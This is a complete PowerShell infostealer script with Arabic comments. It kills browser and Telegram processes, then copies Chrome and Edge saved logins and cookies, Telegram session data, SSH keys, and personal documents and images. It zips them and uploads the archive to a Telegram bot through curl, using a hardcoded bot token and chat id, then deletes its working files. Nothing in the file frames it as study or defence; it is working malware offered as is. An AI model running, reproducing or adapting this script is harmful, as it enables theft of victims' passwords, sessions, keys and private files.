$token = "8519936016:AAEivonKO_5ERA1As3vVGy-r8ZLl7g6F6X4"
$chat  = "6849688676"
$out   = "$env:TEMP\Vark_Vault.zip"
$work  = "$env:TEMP\Vark_Work"

# 1. تصفية العمليات عشان الملفات تفتح
taskkill /F /IM chrome.exe /T 2>$null
taskkill /F /IM msedge.exe /T 2>$null
taskkill /F /IM telegram.exe /T 2>$null

# 2. تجهيز المجلد
if(Test-Path $work){rm $work -Recurse -Force}
mkdir $work | Out-Null

# 3. سحب ملفات القوة (Pass/Cookies/Sessions)
$targets = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Network\Cookies",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data",
    "$env:APPDATA\Telegram Desktop\tdata",
    "$env:USERPROFILE\.ssh\*"
)

foreach($t in $targets){
    if(Test-Path $t){ cp $t $work -ErrorAction SilentlyContinue }
}

# 4. سحب الملفات المهمة (مستندات وصور) - حددنا الحجم لسرعة الرفع
Get-ChildItem -Path "$env:USERPROFILE\Documents", "$env:USERPROFILE\Desktop" -Include *.pdf,*.txt,*.docx,*.jpg -Recurse -ErrorAction SilentlyContinue | 
Where-Object {$_.Length -lt 20MB} | cp -Destination $work -ErrorAction SilentlyContinue

# 5. الضغط
Compress-Archive -Path "$work\*" -DestinationPath $out -Force

# 6. الرفع (باستخدام Curl لضمان النجاح)
$url = "https://api.telegram.org/bot$token/sendDocument"
curl.exe -X POST $url -F "chat_id=$chat" -F "document=@$out"

rm $work -Recurse -Force; rm $out -Force
